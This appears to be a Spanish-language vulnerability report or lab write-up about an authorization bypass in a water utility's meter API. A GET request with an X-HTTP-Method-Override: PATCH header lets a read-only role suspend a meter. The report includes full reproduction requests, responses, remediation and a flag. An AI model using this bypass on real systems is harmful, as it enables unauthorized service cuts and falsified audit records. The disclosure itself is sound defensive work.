# Evasión de control de acceso por orden de evaluación en `X-HTTP-Method-Override` (`GET` → `PATCH` en `/v1/medidores/{numero}`) — Acueducto Cámbulo

**Flag / Sello de auditoría:** `VDP{lote8_a14_hkjjt2ow7a11x4}`

## Resumen

La API `Acueducto Cámbulo · API v1` restringe las operaciones de modificación (`PATCH /v1/medidores/{numero}?estado=...`) únicamente al rol `operacion`, permitiendo a las tarjetas con rol `lectora` (`cambulo-ruta7-nidia-2026`) solo los métodos `GET`, `HEAD` y `OPTIONS`. Sin embargo, por compatibilidad con portátiles antiguos, el servidor acepta la cabecera `X-HTTP-Method-Override` (anunciada en `OPTIONS`), pero evalúa la autorización **antes** de aplicar la sustitución del método HTTP.

Al enviar una petición `GET /v1/medidores/CB-0701?estado=suspendido` con la cabecera `X-HTTP-Method-Override: PATCH`, la capa de autorización comprueba el método original (`GET`, permitido para `lectora`) y deja pasar la solicitud; posteriormente, el enrutador aplica `X-HTTP-Method-Override: PATCH` y ejecuta la suspensión del medidor `CB-0701` a nombre de `Nidia Cuéllar` (`rol: "lectora"`), devolviendo el acta `MAN-0042` con el sello `VDP{lote8_a14_hkjjt2ow7a11x4}`.

---

## Pasos para reproducir

### 1. Descubrir `X-HTTP-Method-Override` y contrastar el control de acceso normal

1. **Consultar `OPTIONS /v1/medidores/CB-0701`:**
   ```http
   OPTIONS /v1/medidores/CB-0701 HTTP/2
   Host: 54b07542c267.vpd.do
   ```
   **Cabeceras relevantes de la respuesta (`200 OK`):**
   ```http
   access-control-allow-headers: Authorization, X-HTTP-Method-Override
   access-control-allow-methods: GET, HEAD, OPTIONS, PATCH
   allow: GET, HEAD, OPTIONS, PATCH
   ```
2. **Comportamiento normal con `PATCH` directo (rechazado con `403`):**
   ```http
   PATCH /v1/medidores/CB-0701?estado=suspendido HTTP/2
   Host: 54b07542c267.vpd.do
   Authorization: Bearer cambulo-ruta7-nidia-2026
   ```
   **Respuesta (`403 Forbidden`):**
   ```json
   {"error":{"code":403,"codigo":"rol_sin_permiso","detalle":"Una tarjeta de lectora no puede usar PATCH. Puede usar: GET, HEAD, OPTIONS."}}
   ```
3. **Comportamiento con `POST` + `X-HTTP-Method-Override: PATCH` (también rechazado con `403`):**
   ```http
   POST /v1/medidores/CB-0701?estado=suspendido HTTP/2
   Host: 54b07542c267.vpd.do
   Authorization: Bearer cambulo-ruta7-nidia-2026
   X-HTTP-Method-Override: PATCH
   ```
   **Respuesta (`403 Forbidden`):**
   ```json
   {"error":{"code":403,"codigo":"rol_sin_permiso","detalle":"Una tarjeta de lectora no puede usar POST. Puede usar: GET, HEAD, OPTIONS."}}
   ```
   Esto demuestra que el control de acceso inspecciona el método HTTP original antes de aplicar `X-HTTP-Method-Override`.

### 2. Evadir la autorización enviando `GET` con `X-HTTP-Method-Override: PATCH`

Como `GET` sí está permitido para el rol `lectora`, se envía:

**Petición completa:**

```http
GET /v1/medidores/CB-0701?estado=suspendido HTTP/2
Host: 54b07542c267.vpd.do
Authorization: Bearer cambulo-ruta7-nidia-2026
X-HTTP-Method-Override: PATCH
```

**Respuesta observada (`200 OK`):**

```json
{
  "acta": {
    "acta": "MAN-0042",
    "medidor": "CB-0701",
    "ruta": 7,
    "antes": "activo",
    "ahora": "suspendido",
    "hecha_por": "Nidia Cuéllar",
    "rol": "lectora",
    "hora": "2026-12-23T23:34:35-05:00",
    "sello": "VDP{lote8_a14_hkjjt2ow7a11x4}"
  }
}
```

El servicio del medidor `CB-0701` (`Finca Los Guaduales`) queda suspendido sin autorización de operación y el acta queda registrada a nombre de `Nidia Cuéllar` (`rol: "lectora"`).

---

## Impacto

- **Corte o reactivación no autorizada del suministro de agua:** cualquier lectora con tarjeta de solo consulta puede suspender o reactivar medidores de su ruta (incluidos puestos de salud, escuelas u hogares comunitarios listados en `/v1/medidores`).
- **Alteración de registros de auditoría:** las maniobras quedan asentadas en el libro a nombre de la lectora, explicando cómo apareció una suspensión atribuida a Nidia Cuéllar sin su consentimiento.

---

## Remediación sugerida

### Corrección de la causa raíz (servidor)

1. **Autorizar después de resolver el método efectivo (y en la propia operación de negocio):**
   - Si se mantiene `X-HTTP-Method-Override`, resolver el método final **antes** de ejecutar el control de acceso por rol, y verificar explícitamente `rol == "operacion"` dentro del controlador de `cambiarMedidor` (defensa en capa de dominio, no solo por middleware de método HTTP).
2. **Restringir `X-HTTP-Method-Override` exclusivamente desde `POST` (nunca desde `GET`):**
   - El método `GET` debe ser estrictamente seguro e idempotente; jamás permitir que `GET` sea sobrescrito a `PATCH`, `PUT` o `DELETE`.
   - Limitar `X-HTTP-Method-Override` únicamente a peticiones `POST` provenientes de clientes autorizados (y documentarlo en `openapi.yaml`).

### Controles adicionales de defensa en profundidad

3. **Retirar el soporte de `X-HTTP-Method-Override`** una vez actualizados los equipos de 2014 para usar `PATCH` nativo.
4. **Invariante de auditoría:** rechazar en el servidor cualquier escritura en el libro de maniobras si `rol != "operacion"`.

---

## Referencias

- **CWE-285:** *Improper Authorization*
- **CWE-863:** *Incorrect Authorization*
- **OWASP API Security Top 10 (API5:2023):** *Broken Function Level Authorization*
